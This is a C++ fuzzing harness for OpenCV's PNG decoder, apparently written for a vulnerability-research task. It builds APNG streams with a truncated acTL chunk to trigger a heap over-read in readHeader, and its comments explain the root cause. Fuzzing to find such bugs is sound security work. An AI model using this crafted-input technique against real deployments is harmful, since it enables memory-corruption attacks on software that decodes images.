#include <cstddef>
#include <cstdint>

#include <opencv2/opencv.hpp>
#include <fuzzer/FuzzedDataProvider.h>

// H2: cv::PngDecoder::readHeader, APNG acTL path with a truncated tail.
//
// Root cause: readHeader reads fixed offsets out of ancillary chunks
// (acTL: chunk.p+8 and chunk.p+12, guarded only by 'chunk.size == 20')
// while read_chunk allocates from the on-disk 32-bit length field and
// nothing checks that the chunk buffer is actually long enough. If the
// acTL declares length 20 but the file is cut short, the fixed-offset
// reads run past the heap buffer.
//
// New route vs the accepted set: we build an APNG container in the harness
// (PNG sig + valid IHDR + acTL whose declared length is 20 but whose body
// is truncated) and drive it through BOTH imdecode (single image) and
// imdecodemulti (animation path), so the acTL branch of readHeader is
// exercised rather than the PoC's bKGD branch.

namespace {

void put_be32(std::vector<uint8_t>& v, uint32_t x) {
  v.push_back((x >> 24) & 0xFF);
  v.push_back((x >> 16) & 0xFF);
  v.push_back((x >> 8) & 0xFF);
  v.push_back(x & 0xFF);
}

// Build a PNG stream that reaches the acTL branch in readHeader.
// The acTL chunk's declared length is controlled by the fuzzer but the
// stream is truncated by 'truncate_tail' bytes so the on-disk body is
// shorter than the declared length.
std::vector<uint8_t> BuildAPNG(FuzzedDataProvider& fdp) {
  std::vector<uint8_t> out;

  // PNG signature.
  static const uint8_t sig[8] = {0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a};
  out.insert(out.end(), sig, sig + 8);

  // IHDR must be length 13 so that m_chunkIHDR.size == 25 and the chunk
  // loop is entered.
  put_be32(out, 13);                 // length
  out.push_back('I'); out.push_back('H'); out.push_back('D'); out.push_back('R');
  // width, height (carved from fuzzer, but kept modest-ish)
  uint32_t w = fdp.ConsumeIntegralInRange<uint32_t>(1, 64);
  uint32_t h = fdp.ConsumeIntegralInRange<uint32_t>(1, 64);
  put_be32(out, w);
  put_be32(out, h);
  out.push_back(8);  // bit depth
  out.push_back(fdp.ConsumeIntegralInRange<uint8_t>(0, 6)); // color type
  out.push_back(0);  // compression
  out.push_back(0);  // filter
  out.push_back(0);  // interlace
  put_be32(out, 0);  // IHDR CRC (not validated by this decoder path)

  // acTL chunk. The decoder only enters the acTL branch when the chunk
  // length field reads 20 (chunk.size == 20). Let the fuzzer drive the
  // declared length so it can also try non-20 values; and let it decide
  // how many body bytes actually follow (truncation).
  uint32_t declared_len = fdp.ConsumeBool()
                              ? 20u
                              : fdp.ConsumeIntegral<uint32_t>();
  put_be32(out, declared_len);
  out.push_back('a'); out.push_back('c'); out.push_back('T'); out.push_back('L');

  // Number of actual body bytes to emit for the acTL chunk. The fuzzer
  // owns this: fewer than declared_len makes the on-disk tail truncated.
  uint32_t body_avail = fdp.remaining_bytes() > 40 ? 40 : fdp.remaining_bytes();
  uint32_t body_bytes = body_avail ? fdp.ConsumeIntegralInRange<uint32_t>(0, body_avail) : 0;

  for (uint32_t i = 0; i < body_bytes && fdp.remaining_bytes() > 0; ++i) {
    out.push_back(fdp.ConsumeIntegral<uint8_t>());
  }

  // Deliberately do NOT append a CRC or a following IDAT in the truncated
  // case: the buffer ends here, so read_chunk's buffer for acTL is only
  // as long as what we emitted, while readHeader reads fixed offsets up to
  // p+16 assuming chunk.size == 20.
  return out;
}

}  // namespace

extern "C" int LLVMFuzzerTestOneInput(const uint8_t* data, size_t size) {
  if (size < 8) return 0;

  FuzzedDataProvider fdp(data, size);

  // Route A: our hand-built APNG/acTL container drives readHeader's acTL
  // branch. This is the NEW route this harness opens.
  std::vector<uint8_t> apng = BuildAPNG(fdp);
  if (!apng.empty()) {
    try {
      cv::Mat img = cv::imdecode(apng, cv::IMREAD_UNCHANGED);
      (void)img;
    } catch (const cv::Exception&) {}

    // Drive the same crafted bytes through the animation entry point
    // (imdecodemulti) as well, since the acTL/fcTL machinery is the
    // animation path. This calls a project function not in the accepted
    // set and takes a different internal route into the decoder.
    try {
      std::vector<cv::Mat> frames;
      cv::imdecodemulti(apng, cv::IMREAD_UNCHANGED, frames);
    } catch (const cv::Exception&) {}
  }

  // Route B (anchor): also feed the remaining raw fuzz bytes directly to
  // imdecode the same way the reference harness does, so the recorded PoC
  // remains a valid seed and the fuzzer can mutate it freely.
  {
    std::vector<uint8_t> raw(data, data + size);
    try {
      cv::Mat img = cv::imdecode(raw, cv::IMREAD_UNCHANGED);
      (void)img;
    } catch (const cv::Exception&) {}
  }

  return 0;
}